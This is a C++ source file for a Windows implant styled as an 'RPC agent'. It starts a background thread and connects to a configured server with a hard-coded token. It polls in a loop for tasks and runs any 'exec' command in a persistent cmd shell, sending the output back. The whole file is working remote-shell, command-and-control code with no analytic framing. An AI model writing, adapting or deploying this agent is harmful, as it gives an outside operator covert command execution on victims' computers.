#include "pch.h"
#include "rpc_agent.h"

#include <Windows.h>
#include <rpc.h>
#include <stdio.h>
#include <stdlib.h>

#include <string>
#include <thread>

#include "message.h"
#include "persistent_cmd.h"
#include "transport_config.h"
#include "transport_crypto.h"

#pragma comment(lib, "Rpcrt4.lib")

void* __RPC_USER midl_user_allocate(size_t size) {
    return malloc(size);
}

void __RPC_USER midl_user_free(void* ptr) {
    free(ptr);
}

namespace {

RPC_STATUS PerformRpcCall(RPC_BINDING_HANDLE binding, const char* input, unsigned char** output) {
    RPC_STATUS status = RPC_S_OK;
    RpcTryExcept {
        JsonCall(binding, reinterpret_cast<unsigned char*>(const_cast<char*>(input)), output);
    }
    RpcExcept(EXCEPTION_EXECUTE_HANDLER) {
        status = RpcExceptionCode();
    }
    RpcEndExcept
    return status;
}

enum class HeartbeatResult {
    Ready,
    Retry,
    Reauthenticate,
};

bool IsSuccessResponse(const std::string& responseJson) {
    std::string status;
    return transportcrypto::ExtractJsonStringField(responseJson, "status", status) &&
        status == "success";
}

std::string BuildClientId() {
    char computerName[MAX_COMPUTERNAME_LENGTH + 1] = {};
    DWORD size = sizeof(computerName);
    GetComputerNameA(computerName, &size);
    return std::string(computerName) + "_" + std::to_string(GetCurrentProcessId());
}

bool Authenticate(RPC_BINDING_HANDLE binding, const std::string& clientId) {
    const std::string escapedClientId = transportcrypto::EscapeJsonString(clientId);
    const std::string authJson = "{\"type\": \"auth\", \"token\": \"" +
        transportcrypto::EscapeJsonString(rpcconfig::kAuthToken) +
        "\", \"id\": \"" + escapedClientId + "\"}";
    const std::string authEnvelope = transportcrypto::EncodeTransportMessage(authJson);

    unsigned char* response = NULL;
    const RPC_STATUS status = PerformRpcCall(binding, authEnvelope.c_str(), &response);

    std::string responseJson;
    const bool authenticated = status == RPC_S_OK &&
        response != NULL &&
        transportcrypto::DecodeTransportMessage(reinterpret_cast<char*>(response), responseJson) &&
        IsSuccessResponse(responseJson);

    if (!authenticated) {
        char buffer[1024];
        sprintf_s(
            buffer,
            "[AGENT] Auth failed\nstatus=0x%08X\nresponse_ptr=%p\nresponse=%s\n",
            status,
            response,
            response ? reinterpret_cast<char*>(response) : "NULL");
        OutputDebugStringA(buffer);
    }

    if (response != NULL) {
        midl_user_free(response);
    }

    return authenticated;
}

HeartbeatResult ExecuteHeartbeat(
    RPC_BINDING_HANDLE binding,
    const std::string& clientId,
    PersistentCmd& shell) {
    const std::string escapedClientId = transportcrypto::EscapeJsonString(clientId);
    const std::string heartbeatJson = "{\"type\": \"heartbeat\", \"id\": \"" + escapedClientId + "\"}";
    const std::string heartbeatEnvelope = transportcrypto::EncodeTransportMessage(heartbeatJson);

    unsigned char* response = NULL;
    const RPC_STATUS status = PerformRpcCall(binding, heartbeatEnvelope.c_str(), &response);
    if (status != RPC_S_OK) {
        OutputDebugStringA("[AGENT] Heartbeat RPC failed; retrying while keeping authentication.");
        return HeartbeatResult::Retry;
    }

    if (response == NULL) {
        return HeartbeatResult::Retry;
    }

    std::string responseJson;
    const bool decoded = transportcrypto::DecodeTransportMessage(reinterpret_cast<char*>(response), responseJson);
    if (!decoded) {
        midl_user_free(response);
        return HeartbeatResult::Retry;
    }

    std::string responseStatus;
    if (!transportcrypto::ExtractJsonStringField(responseJson, "status", responseStatus)) {
        midl_user_free(response);
        return HeartbeatResult::Retry;
    }

    if (responseStatus != "success") {
        std::string message;
        transportcrypto::ExtractJsonStringField(responseJson, "msg", message);
        midl_user_free(response);
        return message.find("Unauthenticated or disconnected") != std::string::npos
            ? HeartbeatResult::Reauthenticate
            : HeartbeatResult::Retry;
    }

    std::string task;
    if (!transportcrypto::ExtractJsonStringField(responseJson, "task", task)) {
        midl_user_free(response);
        return HeartbeatResult::Retry;
    }

    if (task == "exec") {
        std::string command;
        if (!transportcrypto::ExtractJsonStringField(responseJson, "command", command)) {
            midl_user_free(response);
            return HeartbeatResult::Retry;
        }

        const std::string utf8Result = CmdOutputToUtf8(shell.Execute(command));
        const std::string resultJson = "{\"type\": \"result\", \"command\": \"" +
            transportcrypto::EscapeJsonString(command) +
            "\", \"output\": \"" +
            transportcrypto::EscapeJsonString(utf8Result) +
            "\", \"id\": \"" + escapedClientId + "\"}";
        const std::string resultEnvelope = transportcrypto::EncodeTransportMessage(resultJson);

        unsigned char* resultResponse = NULL;
        PerformRpcCall(binding, resultEnvelope.c_str(), &resultResponse);
        if (resultResponse != NULL) {
            midl_user_free(resultResponse);
        }
    }

    midl_user_free(response);
    return HeartbeatResult::Ready;
}

void RunRpcAgent() {
    RPC_WSTR stringBinding = NULL;
    RPC_BINDING_HANDLE binding = NULL;

    RPC_STATUS status = RpcStringBindingComposeW(
        NULL,
        reinterpret_cast<RPC_WSTR>(const_cast<wchar_t*>(rpcconfig::kProtocolW)),
        reinterpret_cast<RPC_WSTR>(const_cast<wchar_t*>(rpcconfig::kServerAddressW)),
        reinterpret_cast<RPC_WSTR>(const_cast<wchar_t*>(rpcconfig::kEndpointW)),
        NULL,
        &stringBinding);
    if (status != RPC_S_OK) {
        return;
    }

    status = RpcBindingFromStringBindingW(stringBinding, &binding);
    RpcStringFreeW(&stringBinding);
    if (status != RPC_S_OK) {
        return;
    }

    PersistentCmd shell;
    if (!shell.Init()) {
        OutputDebugStringA("[AGENT] Failed to initialize persistent shell.");
        RpcBindingFree(&binding);
        return;
    }

    const std::string clientId = BuildClientId();
    bool authenticated = false;

    while (true) {
        if (!authenticated) {
            authenticated = Authenticate(binding, clientId);
        } else {
            const HeartbeatResult heartbeat = ExecuteHeartbeat(binding, clientId, shell);
            if (heartbeat == HeartbeatResult::Reauthenticate) {
                authenticated = false;
            }
        }

        Sleep(rpcconfig::kHeartbeatIntervalMs);
    }
}

DWORD WINAPI RpcAgentThreadProc(LPVOID lpParam) {
    UNREFERENCED_PARAMETER(lpParam);
    RunRpcAgent();
    return 0;
}

}  // namespace

void StartRpcAgent() {
    HANDLE thread = CreateThread(NULL, 0, RpcAgentThreadProc, NULL, 0, NULL);
    if (thread != NULL) {
        CloseHandle(thread);
    }
}
